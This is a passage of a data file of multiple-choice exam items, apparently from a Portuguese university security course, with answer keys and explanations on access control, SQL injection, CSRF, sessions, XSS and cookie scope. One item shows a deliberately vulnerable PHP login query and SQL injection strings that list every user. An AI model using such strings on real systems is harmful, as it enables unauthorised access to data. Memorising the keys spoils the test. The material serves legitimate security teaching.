    solution: '**C.** Sharing of privilege',
    reasoning:
      'O princípio é separation of privilege, não sharing of privilege. Work factor avalia o esforço necessário para quebrar a proteção, e fail-safe defaults recusa acesso sem autorização.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Fail-safe defaults',
          correct: false,
          explanation:
            'Incorreta. O princípio é separation of privilege, não sharing of privilege. Work factor avalia o esforço necessário para quebrar a proteção, e fail-safe defaults recusa acesso sem autorização.',
        },
        {
          text: 'Work factor',
          correct: false,
          explanation:
            'Incorreta. O princípio é separation of privilege, não sharing of privilege. Work factor avalia o esforço necessário para quebrar a proteção, e fail-safe defaults recusa acesso sem autorização.',
        },
        {
          text: 'Sharing of privilege',
          correct: true,
          explanation:
            'Correta. O princípio é separation of privilege, não sharing of privilege. Work factor avalia o esforço necessário para quebrar a proteção, e fail-safe defaults recusa acesso sem autorização.',
        },
        {
          text: 'Least common mechanism',
          correct: false,
          explanation:
            'Incorreta. O princípio é separation of privilege, não sharing of privilege. Work factor avalia o esforço necessário para quebrar a proteção, e fail-safe defaults recusa acesso sem autorização.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q3-9',
    title: 'ACL ou capabilities (3.9)',
    source: 'Teste 1, 15/11/2023',
    topic: 'sistemas',
    prompt:
      'Consider a bank with a set of safe deposit boxes which store valuables from clients.',
    solution:
      '**B.** Each client having a card which opens a set of boxes is an example of Capabilities.',
    reasoning:
      'A capability acompanha o ator e concede autoridade sobre objetos. Numa ACL, cada objeto tem a sua lista de atores autorizados, que pode incluir vários clientes.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The bank teller checking client access to boxes is an example of Capabilities.',
          correct: false,
          explanation:
            'Incorreta. A capability acompanha o ator e concede autoridade sobre objetos. Numa ACL, cada objeto tem a sua lista de atores autorizados, que pode incluir vários clientes.',
        },
        {
          text: 'Each client having a card which opens a set of boxes is an example of Capabilities.',
          correct: true,
          explanation:
            'Correta. A capability acompanha o ator e concede autoridade sobre objetos. Numa ACL, cada objeto tem a sua lista de atores autorizados, que pode incluir vários clientes.',
        },
        {
          text: 'A set of shared cards which open a family’s box is an example of Access Control Lists.',
          correct: false,
          explanation:
            'Incorreta. A capability acompanha o ator e concede autoridade sobre objetos. Numa ACL, cada objeto tem a sua lista de atores autorizados, que pode incluir vários clientes.',
        },
        {
          text: 'With Access Control Lists, two clients cannot have access to the same box.',
          correct: false,
          explanation:
            'Incorreta. A capability acompanha o ator e concede autoridade sobre objetos. Numa ACL, cada objeto tem a sua lista de atores autorizados, que pode incluir vários clientes.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q4-1',
    title: 'Injeção antes do hash (4.1)',
    source: 'Teste 1, 15/11/2023',
    topic: 'web',
    prompt:
      'Consider the following SQL query, that we have seen in the SQL Injection Lab, and is vulnerable to SQL injection. How could we change the query to list all users in the database?\n\n```php\n$input_uname = $_GET["Username"];\n$input_pwd = $_GET["Password"];\n$hashed_pwd = sha1($input_pwd);\n$sql = "SELECT id, name, eid, salary, birth, ssn, address, email, nickname, Password FROM credential WHERE name=\'$input_uname\' and Password=\'$hashed_pwd\'";\n$result = $conn->query($sql);\n```',
    solution:
      '**D.** Defining Username="\' OR TRUE # " and Password="\' OR TRUE # ".',
    reasoning:
      'A injeção no Username fecha a string, acrescenta uma condição verdadeira e comenta a verificação restante. O Password é transformado por SHA-1 antes da interpolação, por isso a sua sintaxe não chega intacta ao SQL. Parametrizar a query remove esta interpretação de dados como comando.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Defining Username="admin" and Password="\' OR 1=1 # ".',
          correct: false,
          explanation:
            'Incorreta. A injeção no Username fecha a string, acrescenta uma condição verdadeira e comenta a verificação restante. O Password é transformado por SHA-1 antes da interpolação, por isso a sua sintaxe não chega intacta ao SQL. Parametrizar a query remove esta interpretação de dados como comando.',
        },
        {
          text: 'Defining Username="\' OR 1=1 " and Password="\' OR TRUE # ".',
          correct: false,
          explanation:
            'Incorreta. A injeção no Username fecha a string, acrescenta uma condição verdadeira e comenta a verificação restante. O Password é transformado por SHA-1 antes da interpolação, por isso a sua sintaxe não chega intacta ao SQL. Parametrizar a query remove esta interpretação de dados como comando.',
        },
        {
          text: 'It is only possible to list one or less users.',
          correct: false,
          explanation:
            'Incorreta. A injeção no Username fecha a string, acrescenta uma condição verdadeira e comenta a verificação restante. O Password é transformado por SHA-1 antes da interpolação, por isso a sua sintaxe não chega intacta ao SQL. Parametrizar a query remove esta interpretação de dados como comando.',
        },
        {
          text: 'Defining Username="\' OR TRUE # " and Password="\' OR TRUE # ".',
          correct: true,
          explanation:
            'Correta. A injeção no Username fecha a string, acrescenta uma condição verdadeira e comenta a verificação restante. O Password é transformado por SHA-1 antes da interpolação, por isso a sua sintaxe não chega intacta ao SQL. Parametrizar a query remove esta interpretação de dados como comando.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q4-2',
    title: 'Fetch Metadata e CSRF (4.2)',
    source: 'Teste 1, 15/11/2023',
    topic: 'web',
    prompt:
      'Cross-Site Request Forgery (CSRF) is a classical web security attack, that many web proposals seek to mitigate. Which of the following statements is true?',
    solution:
      '**C.** Fetch Metadata headers allow a web server to take decisions on which client requests to accept based on their origin.',
    reasoning:
      'Fetch Metadata descreve o contexto do pedido para uma política de aceitação no servidor. Tokens são segredos ligados à sessão, e SameSite é aplicado pelo navegador ao envio de cookies.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'CSRF tokens allow a web server to receive a whitelist of trustworthy origins.',
          correct: false,
          explanation:
            'Incorreta. Fetch Metadata descreve o contexto do pedido para uma política de aceitação no servidor. Tokens são segredos ligados à sessão, e SameSite é aplicado pelo navegador ao envio de cookies.',
        },
        {
          text: 'Fetch Metadata headers allow a web server to receive a whitelist of trustworthy origins.',
          correct: false,
          explanation:
            'Incorreta. Fetch Metadata descreve o contexto do pedido para uma política de aceitação no servidor. Tokens são segredos ligados à sessão, e SameSite é aplicado pelo navegador ao envio de cookies.',
        },
        {
          text: 'Fetch Metadata headers allow a web server to take decisions on which client requests to accept based on their origin.',
          correct: true,
          explanation:
            'Correta. Fetch Metadata descreve o contexto do pedido para uma política de aceitação no servidor. Tokens são segredos ligados à sessão, e SameSite é aplicado pelo navegador ao envio de cookies.',
        },
        {
          text: 'SameSite=Strict cookies allow a web server to take decisions on which client requests to accept based on their origin.',
          correct: false,
          explanation:
            'Incorreta. Fetch Metadata descreve o contexto do pedido para uma política de aceitação no servidor. Tokens são segredos ligados à sessão, e SameSite é aplicado pelo navegador ao envio de cookies.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q4-3',
    title: 'Gestão de sessões (4.3)',
    source: 'Teste 1, 15/11/2023',
    topic: 'web',
    prompt:
      'Which is the most secure form of session management in web applications?',
    solution:
      '**A.** The server stores all client state, bound to a random token in each session cookie.',
    reasoning:
      'Estado no servidor com um token imprevisível permite revogar a sessão e evita confiar em privilégios fornecidos pelo cliente. Tokens no cliente autenticados corretamente também podem ser seguros; A é a opção conservadora esperada na prova, não uma prova de que C é sempre insegura.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The server stores all client state, bound to a random token in each session cookie.',
          correct: true,
          explanation:
            'Correta. Estado no servidor com um token imprevisível permite revogar a sessão e evita confiar em privilégios fornecidos pelo cliente. Tokens no cliente autenticados corretamente também podem ser seguros; A é a opção conservadora esperada na prova, não uma prova de que C é sempre insegura.',
        },
        {
          text: 'The client manages all its state in its session cookie, which is stored by the server.',
          correct: false,
          explanation:
            'Incorreta. Estado no servidor com um token imprevisível permite revogar a sessão e evita confiar em privilégios fornecidos pelo cliente. Tokens no cliente autenticados corretamente também podem ser seguros; A é a opção conservadora esperada na prova, não uma prova de que C é sempre insegura.',
        },
        {
          text: 'The server manages all client state, stored in an encrypted and MAC-signed session cookie.',
          correct: false,
          explanation:
            'Incorreta. Estado no servidor com um token imprevisível permite revogar a sessão e evita confiar em privilégios fornecidos pelo cliente. Tokens no cliente autenticados corretamente também podem ser seguros; A é a opção conservadora esperada na prova, não uma prova de que C é sempre insegura.',
        },
        {
          text: 'The server stores all client state, bound to the same identifier for all cookies of a client.',
          correct: false,
          explanation:
            'Incorreta. Estado no servidor com um token imprevisível permite revogar a sessão e evita confiar em privilégios fornecidos pelo cliente. Tokens no cliente autenticados corretamente também podem ser seguros; A é a opção conservadora esperada na prova, não uma prova de que C é sempre insegura.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q4-4',
    title: 'GET com efeitos (4.4)',
    source: 'Teste 1, 15/11/2023',
    topic: 'web',
    prompt:
      'It is dangerous for GET requests to have side-effects. Because they are typically:',
    solution: '**A.** All the other options.',
    reasoning:
      'GET de navegação ou recursos pode ser provocado cross-origin e normalmente não precisa de preflight. URL pode persistir em histórico e logs. Uma operação destrutiva não deve depender apenas de um GET autenticado por cookie.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'All the other options.',
          correct: true,
          explanation:
            'Correta. GET de navegação ou recursos pode ser provocado cross-origin e normalmente não precisa de preflight. URL pode persistir em histórico e logs. Uma operação destrutiva não deve depender apenas de um GET autenticado por cookie.',
        },
        {
          text: 'Not blocked by the Same Origin Policy.',
          correct: false,
          explanation:
            'Incorreta. GET de navegação ou recursos pode ser provocado cross-origin e normalmente não precisa de preflight. URL pode persistir em histórico e logs. Uma operação destrutiva não deve depender apenas de um GET autenticado por cookie.',
        },
        {
          text: 'Not pre-flighted according to the CORS.',
          correct: false,
          explanation:
            'Incorreta. GET de navegação ou recursos pode ser provocado cross-origin e normalmente não precisa de preflight. URL pode persistir em histórico e logs. Uma operação destrutiva não deve depender apenas de um GET autenticado por cookie.',
        },
        {
          text: 'Kept in server logs and browser history.',
          correct: false,
          explanation:
            'Incorreta. GET de navegação ou recursos pode ser provocado cross-origin e normalmente não precisa de preflight. URL pode persistir em histórico e logs. Uma operação destrutiva não deve depender apenas de um GET autenticado por cookie.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q4-5',
    title: 'Classificar ataques Web (4.5)',
    source: 'Teste 1, 15/11/2023',
    topic: 'web',
    prompt:
      'We have seen various web attacks. Which of the following sentences is true?',
    solution: '**B.** XS-Leaks are a class of client-side attacks.',
    reasoning:
      'A chave B classifica XS-Leaks pelo mecanismo no navegador. IDOR resulta de autorização inadequada no servidor; XSS executa script no cliente. CSRF envolve o navegador, mas a aula classifica-o pelo abuso da confiança do servidor em pedidos autenticados. Esta classificação depende do critério adotado, não só de onde se inicia o pedido.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Insecure Direct Object Reference (IDOR) is a class of client-side attacks.',
          correct: false,
          explanation:
            'Incorreta. A chave B classifica XS-Leaks pelo mecanismo no navegador. IDOR resulta de autorização inadequada no servidor; XSS executa script no cliente. CSRF envolve o navegador, mas a aula classifica-o pelo abuso da confiança do servidor em pedidos autenticados. Esta classificação depende do critério adotado, não só de onde se inicia o pedido.',
        },
        {
          text: 'XS-Leaks are a class of client-side attacks.',
          correct: true,
          explanation:
            'Correta. A chave B classifica XS-Leaks pelo mecanismo no navegador. IDOR resulta de autorização inadequada no servidor; XSS executa script no cliente. CSRF envolve o navegador, mas a aula classifica-o pelo abuso da confiança do servidor em pedidos autenticados. Esta classificação depende do critério adotado, não só de onde se inicia o pedido.',
        },
        {
          text: 'Cross-Site Request Forgery (CSRF) is a class of client-side attacks.',
          correct: false,
          explanation:
            'Incorreta. A chave B classifica XS-Leaks pelo mecanismo no navegador. IDOR resulta de autorização inadequada no servidor; XSS executa script no cliente. CSRF envolve o navegador, mas a aula classifica-o pelo abuso da confiança do servidor em pedidos autenticados. Esta classificação depende do critério adotado, não só de onde se inicia o pedido.',
        },
        {
          text: 'Cross-Site Scripting (XSS) is a class of server-side attacks.',
          correct: false,
          explanation:
            'Incorreta. A chave B classifica XS-Leaks pelo mecanismo no navegador. IDOR resulta de autorização inadequada no servidor; XSS executa script no cliente. CSRF envolve o navegador, mas a aula classifica-o pelo abuso da confiança do servidor em pedidos autenticados. Esta classificação depende do critério adotado, não só de onde se inicia o pedido.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q4-6',
    title: 'Distinguir DOM XSS (4.6)',
    source: 'Teste 1, 15/11/2023',
    topic: 'web',
    prompt:
      'The figure illustrates a typical example of Cross-Site Scripting (XSS) attack, namely:\n\nFigure transcribed: (1) the attacker crafts a URL containing a malicious string and sends it to the victim; (2) the victim opens it and requests the URL without the malicious string; (3) the website sends a response containing a legitimate script; (4) that script inserts the malicious string into the page, where the browser executes it; (5) sensitive information is sent to the attacker.',
    solution: '**A.** A DOM-based XSS subtype.',
    reasoning:
      'A string maliciosa nem sequer é enviada ao servidor, por exemplo se estiver no fragmento URL. O script legítimo lê-a no cliente e coloca-a num sink inseguro: é DOM XSS.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'A DOM-based XSS subtype.',
          correct: true,
          explanation:
            'Correta. A string maliciosa nem sequer é enviada ao servidor, por exemplo se estiver no fragmento URL. O script legítimo lê-a no cliente e coloca-a num sink inseguro: é DOM XSS.',
        },
        {
          text: 'A Cross-Frame Scripting (XFS) subtype.',
          correct: false,
          explanation:
            'Incorreta. A string maliciosa nem sequer é enviada ao servidor, por exemplo se estiver no fragmento URL. O script legítimo lê-a no cliente e coloca-a num sink inseguro: é DOM XSS.',
        },
        {
          text: 'A stored XSS subtype.',
          correct: false,
          explanation:
            'Incorreta. A string maliciosa nem sequer é enviada ao servidor, por exemplo se estiver no fragmento URL. O script legítimo lê-a no cliente e coloca-a num sink inseguro: é DOM XSS.',
        },
        {
          text: 'A reflected XSS subtype.',
          correct: false,
          explanation:
            'Incorreta. A string maliciosa nem sequer é enviada ao servidor, por exemplo se estiver no fragmento URL. O script legítimo lê-a no cliente e coloca-a num sink inseguro: é DOM XSS.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q4-7',
    title: 'Domain e Path dos cookies (4.7)',
    source: 'Teste 1, 15/11/2023',
    topic: 'web',
    prompt:
      'Assuming the traditional configuration SameSite=None, when does a browser send a cookie to a server based on its origin? Choose the correct filling for the table.\n\n| Request to URL | Domain=login.fsi.pt; Path=/ | Domain=fsi.pt; Path=/ | Domain=fsi.pt; Path=/my/home |\n| --- | --- | --- | --- |\n| login.fsi.pt | 1 | 2 | 3 |\n| fsi.pt/my | 4 | 5 | 6 |',
    solution: '**B.** 1=Yes, 2=Yes, 3=No, 4=No, 5=Yes, 6=No.',
    reasoning:
      'Domain=fsi.pt inclui o subdomínio login.fsi.pt, mas Domain=login.fsi.pt não inclui fsi.pt. Path=/my/home não corresponde a / nem a /my. Assume-se transporte HTTPS e restantes condições de envio satisfeitas; SameSite=None moderno também exige Secure.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: '1=Yes, 2=No, 3=No, 4=Yes, 5=Yes, 6=Yes.',
          correct: false,
          explanation:
            'Incorreta. Domain=fsi.pt inclui o subdomínio login.fsi.pt, mas Domain=login.fsi.pt não inclui fsi.pt. Path=/my/home não corresponde a / nem a /my. Assume-se transporte HTTPS e restantes condições de envio satisfeitas; SameSite=None moderno também exige Secure.',
        },
        {
          text: '1=Yes, 2=Yes, 3=No, 4=No, 5=Yes, 6=No.',
          correct: true,
          explanation:
            'Correta. Domain=fsi.pt inclui o subdomínio login.fsi.pt, mas Domain=login.fsi.pt não inclui fsi.pt. Path=/my/home não corresponde a / nem a /my. Assume-se transporte HTTPS e restantes condições de envio satisfeitas; SameSite=None moderno também exige Secure.',
        },
        {
          text: '1=Yes, 2=Yes, 3=No, 4=No, 5=No, 6=Yes.',
          correct: false,
          explanation:
            'Incorreta. Domain=fsi.pt inclui o subdomínio login.fsi.pt, mas Domain=login.fsi.pt não inclui fsi.pt. Path=/my/home não corresponde a / nem a /my. Assume-se transporte HTTPS e restantes condições de envio satisfeitas; SameSite=None moderno também exige Secure.',
        },
        {
          text: '1=No, 2=No, 3=Yes, 4=No, 5=No, 6=Yes.',
          correct: false,
          explanation:
            'Incorreta. Domain=fsi.pt inclui o subdomínio login.fsi.pt, mas Domain=login.fsi.pt não inclui fsi.pt. Path=/my/home não corresponde a / nem a /my. Assume-se transporte HTTPS e restantes condições de envio satisfeitas; SameSite=None moderno também exige Secure.',
        },
      ],
    },
  },
];
